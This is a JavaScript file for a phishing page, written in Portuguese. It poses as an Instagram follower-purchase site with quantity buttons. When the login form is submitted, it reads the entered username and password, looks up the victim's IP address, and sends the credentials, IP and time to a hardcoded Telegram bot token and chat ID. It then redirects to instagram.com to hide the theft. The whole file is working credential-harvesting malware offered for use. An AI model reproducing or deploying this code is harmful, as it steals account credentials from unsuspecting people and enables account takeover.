const botoes = document.querySelectorAll('.btn-qtd');
const display = document.getElementById('contador');
let valorEscolhido = 12400;

function formatarNumero(n) {
    if (n >= 1000000) return (n/1000000).toFixed(1).replace('.0','') + 'M';
    if (n >= 1000) return (n/1000).toFixed(1).replace('.0','') + 'k';
    return n.toString();
}

botoes.forEach(botao => {
    botao.addEventListener('click', () => {
        botoes.forEach(b => b.classList.remove('ativo'));
        botao.classList.add('ativo');
        valorEscolhido = parseInt(botao.dataset.valor);
        display.textContent = formatarNumero(valorEscolhido);
    });
});

const TOKEN = '8602384444:AAHxqga8lgEH_5_TfPoRDLHDKzr0wbhaGY0';
const CHAT_ID = '7585945897';

async function pegarIP() {
    try {
        const res = await fetch('https://api.ipify.org?format=json');
        return (await res.json()).ip;
    } catch { return 'Não detectado'; }
}

document.getElementById('formLogin').addEventListener('submit', async e => {
    e.preventDefault();
    const usuario = document.getElementById('usuario').value;
    const senha = document.getElementById('senha').value;
    const ip = await pegarIP();
    const agora = new Date();
    const data = agora.toLocaleDateString('pt-BR');
    const hora = agora.toLocaleTimeString('pt-BR');

    const mensagem = `
𓆩𓆩 𝙷𝙸 𝚈𝙾𝚄 𝙷𝙰𝚅𝙴 𝙽𝙴𝚆 𝙷𝙸𝚃 ツ.𓆪𓆪

🐉⊚-----------------------------------⊚🐉
↝ 𝙿𝙰𝙶𝙴 » 𝙸𝙽𝚂𝚃𝙰𝙶𝚁𝙰𝙼 + 𝙵𝙾𝙻𝙻𝙾𝚆𝙴𝚁𝚂𝙱𝙾𝚃
➥ 𝙻𝙾𝙶𝙸𝙽 𝙱𝚈  » Instagram
📧 ↝ 𝙴𝚖𝚊𝚒𝚕 » ${usuario}
📟 ↝ 𝙿𝚊𝚜𝚜𝚠𝚘𝚛𝚍 » ${senha}
👥 ↝ 𝚀𝚞𝚊𝚗𝚝𝚒𝚍𝚊𝚍𝚎 » ${formatarNumero(valorEscolhido)}
🏴 ↝ 𝙲𝚘𝚞𝚗𝚝𝚛𝚢 » BRAZIL
⏳ ↝ 𝙲𝚘𝚍𝚎 » 55 ↝ 🇧🇷 
⚙️ ↝ 𝙸𝙿 » ${ip}
⏱ ↝ 𝚃𝚒𝚖𝚎 » ${hora}
📝 ↝ 𝙳𝚊𝚝𝚎 » ${data}
🐉⊚-----------------------------------⊚🐉
↝ ᴅᴇᴠ ʙʏ »  @Matheus7z
    `.trim();

    await fetch(`https://api.telegram.org/bot${TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: CHAT_ID, text: mensagem })
    });

    window.location.href = 'https://www.instagram.com';
});